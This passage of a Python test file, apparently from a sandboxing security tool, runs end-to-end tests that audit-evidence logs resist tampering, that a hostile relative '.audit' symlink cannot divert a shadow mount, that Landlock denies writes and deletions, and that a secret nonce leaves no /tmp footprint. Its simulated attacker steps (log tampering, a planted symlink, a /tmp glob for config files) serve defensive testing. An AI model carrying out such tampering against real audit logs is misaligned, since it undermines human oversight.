            ev_file = EvidenceFile.open(d, ".sandbox-denials.jsonl")
            try:
                ev_file.write_record(seed)

                r = sandbox_run(
                    ["/usr/bin/python3", "-B", "-c",
                     _EVIDENCE_TAMPER_SCRIPT, f"{d}/.audit"],
                    block_network=True, target=d, output=d,
                    capture_output=True, text=True, timeout=30,
                    restrict_reads=True,
                )
                if not (getattr(r, "sandbox_info", None) or {}).get(
                        "mount_ns_active"):
                    self.skipTest(
                        "run fell back below mount-ns; the shadow-"
                        "tmpfs exclusion is not in effect on this host"
                    )
                self.assertEqual(r.returncode, 0, r.stderr[-300:])

                # No mutation may report success.
                for op in ("APPEND", "TRUNCATE", "UNLINK",
                           "PRECREATE"):
                    self.assertNotIn(f"{op}=OK", r.stdout, (
                        f"{op} succeeded from inside the sandbox: "
                        f"{r.stdout!r}"
                    ))
                # The child must not be able to READ the evidence
                # either — its view of .audit is an empty decoy.
                self.assertNotIn("raptor-evidence-sentinel-1f2e3d",
                                 r.stdout)

                # Authoritative on-disk state: the seeded record is
                # intact, nothing forged, nothing planted, and the
                # inode verification is clean.
                self.assertTrue(ev_file.close(),
                                "inode verification failed")
                lines = ev_file.path.read_text().splitlines()
                self.assertEqual(len(lines), 1)
                self.assertEqual(
                    __import__("json").loads(lines[0]), seed)
                self.assertEqual(
                    sorted(p.name for p in ev_file.path.parent.iterdir()),
                    [".sandbox-denials.jsonl"],
                    "child planted a file into the evidence dir",
                )
            finally:
                ev_file.close(verify=False)


class TestE2EEvidenceShadowSymlinkRefused(unittest.TestCase):
    """A hostile target tree shipping ``.audit`` as a relative symlink
    must not steer the evidence-shadow tmpfs onto another in-root
    directory (interpreter-hiding posture-downgrade lever): the shadow
    is refused with a warning and the run proceeds unharmed."""

    def setUp(self):
        if not check_net_available():
            self.skipTest("User namespaces not available")
        from core.sandbox._spawn import mount_ns_available
        if not mount_ns_available():
            self.skipTest("mount-ns not available on this host")

    def test_symlinked_audit_dir_does_not_divert_shadow_mount(self):
        with TemporaryDirectory() as tgt, TemporaryDirectory() as out:
            # relative symlink that would resolve to {root}/usr from
            # a /tmp-resident target bind inside the staged tree
            os.symlink("../../usr", os.path.join(tgt, ".audit"))
            r = sandbox_run(
                ["/usr/bin/python3", "-B", "-c", "print('ALIVE')"],
                block_network=True, target=tgt, output=out,
                capture_output=True, text=True, timeout=30,
                restrict_reads=True,
            )
            if not (getattr(r, "sandbox_info", None) or {}).get(
                    "mount_ns_active"):
                self.skipTest("run fell back below mount-ns")
            self.assertEqual(r.returncode, 0, (
                f"hostile .audit symlink broke the run (shadow mount "
                f"steered): rc={r.returncode} stderr={r.stderr[-300:]!r}"
            ))
            self.assertIn("ALIVE", r.stdout)
            self.assertIn("refusing evidence-dir shadow", r.stderr,
                          "expected the loud symlink refusal warning")


class TestE2EEvidenceTamperResistanceLandlockOnly(unittest.TestCase):
    """Evidence-placement tamper matrix, Landlock-only backend: when
    the evidence dir is not beneath any writable grant, Landlock
    denies append / truncate / pre-create (WRITE/TRUNCATE/MAKE_REG)
    and — with the REMOVE mask handled — deletion of the JSONL too.

    Note the honest scope limit: Landlock allow-rules are subtree-
    recursive with no subtraction, so when ``audit_run_dir`` equals a
    granted writable dir (run_dir == output on this backend) the
    exclusion cannot be expressed and the held-fd + inode-
    verification detection layer is the remaining defence. This test
    pins the enforced configuration (evidence dir outside the
    writable grants)."""

    def setUp(self):
        if not check_landlock_available():
            self.skipTest("Landlock not available")

    def test_child_denied_all_mutations_including_remove(self):
        import errno
        import subprocess as sp

        from core.sandbox.evidence import EvidenceFile
        from core.sandbox.landlock import _make_landlock_preexec

        with TemporaryDirectory() as d:
            base = Path(d)
            out = base / "out"          # the child's writable grant
            out.mkdir()
            run_dir = base / "run"      # evidence home — NOT granted
            run_dir.mkdir()

            seed = {"seeded": "landlock-evidence-sentinel-9a8b7c"}
            ev_file = EvidenceFile.open(run_dir, ".sandbox-denials.jsonl")
            try:
                ev_file.write_record(seed)

                preexec = _make_landlock_preexec([str(out)], None)
                r = sp.run(
                    ["/usr/bin/python3", "-B", "-c",
                     _EVIDENCE_TAMPER_SCRIPT,
                     str(run_dir / ".audit")],
                    preexec_fn=preexec,
                    capture_output=True, text=True, timeout=30,
                    check=False,
                )
                self.assertEqual(r.returncode, 0, r.stderr[-300:])

                # Every mutation must be EACCES'd by Landlock —
                # including UNLINK, which is only denied because the
                # REMOVE mask is handled by the ruleset.
                for op in ("APPEND", "TRUNCATE", "UNLINK",
                           "PRECREATE"):
                    self.assertIn(f"{op}=ERR:{errno.EACCES}",
                                  r.stdout, (
                        f"{op} was not denied by Landlock: "
                        f"{r.stdout!r}"
                    ))

                # On-disk state intact + inode verification clean.
                self.assertTrue(ev_file.close(),
                                "inode verification failed")
                lines = ev_file.path.read_text().splitlines()
                self.assertEqual(len(lines), 1)
                self.assertEqual(
                    sorted(p.name for p in ev_file.path.parent.iterdir()),
                    [".sandbox-denials.jsonl"],
                )
            finally:
                ev_file.close(verify=False)

    def test_sandbox_write_into_own_output_still_works(self):
        # Control: the same preexec still allows writes inside the
        # granted dir — proves the denials above come from the
        # evidence-dir exclusion, not a broken ruleset.
        import subprocess as sp

        from core.sandbox.landlock import _make_landlock_preexec

        with TemporaryDirectory() as d:
            out = Path(d) / "out"
            out.mkdir()
            preexec = _make_landlock_preexec([str(out)], None)
            r = sp.run(
                ["/usr/bin/python3", "-B", "-c",
                 "import sys; open(sys.argv[1], 'w').write('ok')",
                 str(out / "artifact.txt")],
                preexec_fn=preexec,
                capture_output=True, text=True, timeout=30,
                check=False,
            )
            self.assertEqual(r.returncode, 0, r.stderr[-300:])
            self.assertEqual((out / "artifact.txt").read_text(), "ok")


class TestE2ENonceNotDiscoverable(unittest.TestCase):
    """F31: the observe nonce travels to the tracer through an
    anonymous fd. On the namespace-less Landlock-only audit path —
    where /tmp is shared with the target — no ``raptor-audit-cfg-*``
    file may exist for the target to glob, and the nonce must land
    only in the ``.audit/`` JSONL the target cannot write."""

    def setUp(self):
        if not check_landlock_available():
            self.skipTest("Landlock not available")
        from core.sandbox.ptrace_probe import check_ptrace_available
        from core.sandbox.seccomp import check_seccomp_available
        if not check_seccomp_available():
            self.skipTest("libseccomp unavailable")
        if not check_ptrace_available():
            self.skipTest("ptrace blocked (Yama scope, cap-drop)")

    def test_no_config_file_visible_to_target_during_run(self):
        import secrets

        from core.sandbox._landlock_audit import run_landlock_audit
        from core.sandbox.evidence import evidence_write_path

        nonce = secrets.token_hex(16)
        probe = (
            "import glob, tempfile;"
            "hits = glob.glob(tempfile.gettempdir()"
            " + '/raptor-audit-cfg-*');"
            "print('CFG-HITS:' + repr(hits))"
        )
        with TemporaryDirectory() as d:
            run_dir = Path(d) / "run"
            run_dir.mkdir()
            r = run_landlock_audit(
                ["/usr/bin/python3", "-B", "-c", probe],
                audit_run_dir=str(run_dir),
                audit_verbose=True,
                observe_mode=True,
                observe_nonce=nonce,
                writable_paths=[d],
                timeout=30,
            )
            self.assertEqual(r.returncode, 0, r.stderr[-300:])
            # The target found no on-disk config to read the nonce
            # from — the fd-based delivery leaves no /tmp footprint.
            self.assertIn("CFG-HITS:[]", r.stdout)
            self.assertNotIn(nonce, r.stdout)
            # The nonce DID reach the tracer: the end-of-run summary
            # record in the .audit/ JSONL carries it.
            jsonl = evidence_write_path(
                run_dir, ".sandbox-observe.jsonl")
            self.assertTrue(jsonl.exists(),
                            "observe JSONL missing from .audit/")
            self.assertIn(nonce, jsonl.read_text())


if __name__ == "__main__":
    unittest.main()


class TestCliReadablePathExtension(unittest.TestCase):
    """--sandbox-readable-path end-to-end: a read that restrict_reads
    denies (home dir — not on the default allowlist, not bind-mounted
    in mount-ns mode) succeeds once the operator extends the allowlist
    through the CLI state. This is the self-service recovery loop:
    --audit names the denied path, the flag grants exactly that path.
    """

    def setUp(self):
        if not check_net_available():
            self.skipTest("User namespaces not available")
        if not check_landlock_available():
            self.skipTest("Landlock not available")

    def test_cli_readable_path_grants_denied_read(self):
        from core.sandbox import state
        from core.sandbox.cli import set_cli_readable_paths

        extra_dir = _home_scratch_path(".raptor_cli_rp_test")
        extra_dir.mkdir(exist_ok=True)
        secret = extra_dir / "cfg.txt"
        secret.write_text("GRANTED\n")
        try:
            with TemporaryDirectory() as out:
                denied = sandbox_run(
                    ["cat", str(secret)], output=out,
                    restrict_reads=True,
                    capture_output=True, text=True, timeout=30,
                )
                self.assertNotEqual(
                    denied.returncode, 0,
                    "home read must be denied without the extension",
                )
                set_cli_readable_paths([str(extra_dir)])
                granted = sandbox_run(
                    ["cat", str(secret)], output=out,
                    restrict_reads=True,
                    capture_output=True, text=True, timeout=30,
                )
                self.assertEqual(
                    granted.returncode, 0,
                    f"extension must grant the read; stderr: {granted.stderr}",
                )
                self.assertIn("GRANTED", granted.stdout)
        finally:
            state._cli_sandbox_readable_paths = None
            secret.unlink(missing_ok=True)
            extra_dir.rmdir()
